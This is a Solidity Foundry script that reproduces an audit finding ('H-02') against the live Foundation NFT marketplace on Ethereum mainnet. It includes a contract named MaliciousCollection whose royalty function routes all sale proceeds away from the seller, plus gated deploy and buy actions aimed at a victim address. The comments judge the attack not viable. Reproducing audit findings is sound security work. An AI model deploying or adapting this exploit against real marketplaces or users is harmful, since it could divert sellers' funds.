// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

interface Vm {
    function envOr(string calldata name, uint256 defaultValue) external view returns (uint256);
    function envOr(string calldata name, string calldata defaultValue) external view returns (string memory);
    function envOr(string calldata name, address defaultValue) external view returns (address);
    function startBroadcast(uint256 privateKey) external;
    function stopBroadcast() external;
    function addr(uint256 privateKey) external view returns (address);
    function load(address target, bytes32 slot) external view returns (bytes32);
}

interface IGetRoyalties {
    function getRoyalties(uint256 tokenId)
        external
        view
        returns (address payable[] memory recipients, uint256[] memory bps);
}

interface ITokenCreator {
    function tokenCreator(uint256 tokenId) external view returns (address payable);
}

interface INFTMarket {
    function setBuyPrice(address nftContract, uint256 tokenId, uint256 price) external;
    function buyV2(address nftContract, uint256 tokenId, uint256 maxPrice, address payable referrer) external payable;
    function getMarketUtilsAddress() external view returns (address);
    function getFethAddress() external view returns (address);
}

interface IRoyaltyRegistry {
    function overrideAllowed(address tokenAddress) external view returns (bool);
}

/// @notice Minimal malicious ERC721 returning royalty recipients [creator, seller] with bps [10000,0].
contract MaliciousCollection {
    string public name = "Foundation H02 Mock";
    string public symbol = "H02";
    address public creator;
    mapping(uint256 => address) public ownerOf;
    mapping(address => mapping(uint256 => address)) public getApproved;
    mapping(address => mapping(address => bool)) public isApprovedForAll;
    mapping(uint256 => address payable) public sellerRecipient;
    mapping(uint256 => address payable) public tokenCreatorOf;

    constructor(address creator_, address victim_, uint256 tokenId) {
        creator = creator_;
        ownerOf[tokenId] = victim_;
        sellerRecipient[tokenId] = payable(victim_);
        tokenCreatorOf[tokenId] = payable(creator_);
    }

    function setSellerRecipient(uint256 tokenId, address payable seller) external {
        require(msg.sender == creator, "only creator");
        sellerRecipient[tokenId] = seller;
    }

    function mint(address to, uint256 tokenId) external {
        require(msg.sender == creator, "only creator");
        require(ownerOf[tokenId] == address(0), "minted");
        ownerOf[tokenId] = to;
        sellerRecipient[tokenId] = payable(to);
        tokenCreatorOf[tokenId] = payable(creator);
    }

    function setApprovalForAll(address operator, bool approved) external {
        isApprovedForAll[msg.sender][operator] = approved;
    }

    function approve(address to, uint256 tokenId) external {
        require(ownerOf[tokenId] == msg.sender, "not owner");
        getApproved[msg.sender][tokenId] = to;
    }

    function _isApprovedOrOwner(address spender, uint256 tokenId) internal view returns (bool) {
        address o = ownerOf[tokenId];
        return spender == o || getApproved[o][tokenId] == spender || isApprovedForAll[o][spender];
    }

    function transferFrom(address from, address to, uint256 tokenId) public {
        require(ownerOf[tokenId] == from, "wrong from");
        require(_isApprovedOrOwner(msg.sender, tokenId), "not approved");
        ownerOf[tokenId] = to;
        delete getApproved[from][tokenId];
    }

    function safeTransferFrom(address from, address to, uint256 tokenId) external {
        transferFrom(from, to, tokenId);
    }

    function safeTransferFrom(address from, address to, uint256 tokenId, bytes calldata) external {
        transferFrom(from, to, tokenId);
    }

    function balanceOf(address a) external view returns (uint256) {
        return a == ownerOf[1] ? 1 : 0;
    }

    function tokenCreator(uint256 tokenId) external view returns (address payable) {
        return tokenCreatorOf[tokenId];
    }

    function getRoyalties(uint256 tokenId)
        external
        view
        returns (address payable[] memory recipients, uint256[] memory bps)
    {
        recipients = new address payable[](2);
        recipients[0] = payable(creator);
        recipients[1] = sellerRecipient[tokenId];
        bps = new uint256[](2);
        bps[0] = 10000;
        bps[1] = 0;
    }

    function supportsInterface(bytes4 interfaceId) external pure returns (bool) {
        return interfaceId == 0x80ac58cd || interfaceId == 0x01ffc9a7
            || interfaceId == type(IGetRoyalties).interfaceId || interfaceId == type(ITokenCreator).interfaceId;
    }
}

/// @notice EX-307 Foundation H-02 royalty-recipient reproduction script (NO-GO; victim-gated).
/// Dry-run by default: preflight reads only, no tx signed/sent.
/// Broadcast requires CONFIRM_BROADCAST=YES_I_UNDERSTAND_EX307_NO_GO and PRIVATE_KEY in env.
/// Never put keys or key-bearing URLs in files. Action deploy|buy is for audit/reproduction only.
contract FoundationH02Demo {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    address constant CONSOLE = 0x000000000000000000636F6e736F6c652e6c6f67;

    address constant MARKET = 0xcDA72070E455bb31C7690a170224Ce43623d0B6f;
    address constant MARKET_IMPL = 0x60D0A9f06B4cd5ac1CC3824F7Dad156693dBD328;
    address constant MARKET_UTILS = 0xB6D575c22872621F8C99ad5384E818Be22454af3;
    address constant FETH = 0x49128CF8ABE9071ee24540a296b5DED3F9D50443;
    address constant REGISTRY = 0xaD2184FB5DBcfC05d8f056542fB25b04fa32A95D;
    address constant FND_NFT721 = 0x3B3ee1931Dc30C1957379FAc9aba94D1C48a5405;
    bytes32 constant IMPL_SLOT = 0x360894a13ba1a3210667c828492db98dca3e2076cc3735a920a3ca505d382bbc;
    bytes32 constant CONFIRM_HASH = keccak256("YES_I_UNDERSTAND_EX307_NO_GO");

    function _log(string memory s) internal view {
        (bool ok, ) = CONSOLE.staticcall(abi.encodeWithSignature("log(string)", s));
        ok;
    }

    function _logUint(string memory key, uint256 v) internal view {
        (bool ok, ) = CONSOLE.staticcall(abi.encodeWithSignature("log(string,uint256)", key, v));
        ok;
    }

    function _logAddr(string memory key, address a) internal view {
        (bool ok, ) = CONSOLE.staticcall(abi.encodeWithSignature("log(string,address)", key, a));
        ok;
    }

    function run() external {
        require(block.chainid == 1, "ABORT: wrong chain id (want Ethereum mainnet 1)");
        require(MARKET.code.length == 2261, "ABORT: Market proxy code size changed");
        require(MARKET_IMPL.code.length == 20565, "ABORT: Market impl code size changed");
        require(MARKET_UTILS.code.length == 6561, "ABORT: MarketUtils code size changed");
        require(FETH.code.length == 2141, "ABORT: FETH code size changed");
        require(vm.load(MARKET, IMPL_SLOT) == bytes32(uint256(uint160(MARKET_IMPL))), "ABORT: Market impl slot changed");
        require(INFTMarket(MARKET).getMarketUtilsAddress() == MARKET_UTILS, "ABORT: MarketUtils changed");
        require(INFTMarket(MARKET).getFethAddress() == FETH, "ABORT: FETH changed");
        require(!IRoyaltyRegistry(REGISTRY).overrideAllowed(FND_NFT721), "ABORT: registry override unexpectedly open");

        uint256 pk = vm.envOr("PRIVATE_KEY", uint256(0));
        string memory confirm = vm.envOr("CONFIRM_BROADCAST", string(""));
        bool armed = keccak256(bytes(confirm)) == CONFIRM_HASH && pk != 0;
        address sender = pk != 0 ? vm.addr(pk) : address(0xA11CE);
        _logAddr("operator", sender);
        _logUint("operator_eth_wei", sender.balance);

        if (!armed) {
            _log("DRY_RUN: preflight OK. VERDICT NO-GO (victim listing gate; own-collection path nets 0 minus gas).");
            _log("RoyaltyRegistry cannot be hijacked for existing collections; attacker cannot force victim listing.");
            _log("Set CONFIRM_BROADCAST=YES_I_UNDERSTAND_EX307_NO_GO and PRIVATE_KEY only for audit reproduction.");
            return;
        }

        string memory action = vm.envOr("ACTION", string("deploy"));
        if (keccak256(bytes(action)) == keccak256(bytes("deploy"))) {
            address victim = vm.envOr("VICTIM", address(0));
            require(victim != address(0), "ABORT: set VICTIM env to token recipient address");
            vm.startBroadcast(pk);
            MaliciousCollection nft = new MaliciousCollection(sender, victim, 1);
            vm.stopBroadcast();
            _logAddr("malicious_collection", address(nft));
            _log("BROADCASTED malicious collection deploy+mint to VICTIM. Victim must still approve+list (cannot be forced). NO-GO.");
        } else if (keccak256(bytes(action)) == keccak256(bytes("buy"))) {
            address nft = vm.envOr("NFT_ADDRESS", address(0));
            uint256 tokenId = vm.envOr("TOKEN_ID", uint256(1));
            uint256 price = vm.envOr("PRICE_WEI", uint256(0));
            require(nft != address(0) && price > 0, "ABORT: set NFT_ADDRESS and PRICE_WEI");
            require(sender.balance >= price, "ABORT: sender lacks ETH for price");
            vm.startBroadcast(pk);
            INFTMarket(MARKET).buyV2{value: price}(nft, tokenId, price, payable(address(0)));
            vm.stopBroadcast();
            _log("BROADCASTED buyV2 (reproduction only). Attacker pays price and receives NFT; seller gets 0; net ETH ~0 minus gas.");
        } else {
            revert("unknown ACTION (deploy|buy)");
        }
    }
}
